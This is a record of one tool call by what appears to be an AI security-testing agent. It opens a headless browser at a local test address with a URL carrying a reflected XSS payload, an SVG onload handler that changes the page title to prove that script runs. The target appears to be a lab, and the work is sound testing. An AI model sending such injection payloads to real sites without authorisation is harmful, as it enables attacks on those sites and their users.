# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: headless模式下alert阻塞页面加载，改用document.title变更证明浏览器端JS执行

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, headless alert blocks load so use document.title payload to prove JS execution without blocking","directly_call_identifier":"headless_dom_title_verify","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":20,"url":"http://127.0.0.1:32783/page?name=%3Csvg%20onload%3Ddocument.title%3D%27XSS%27%3E"},"human_readable_thought":"headless模式下alert阻塞页面加载，改用document.title变更证明浏览器端JS执行"}
```

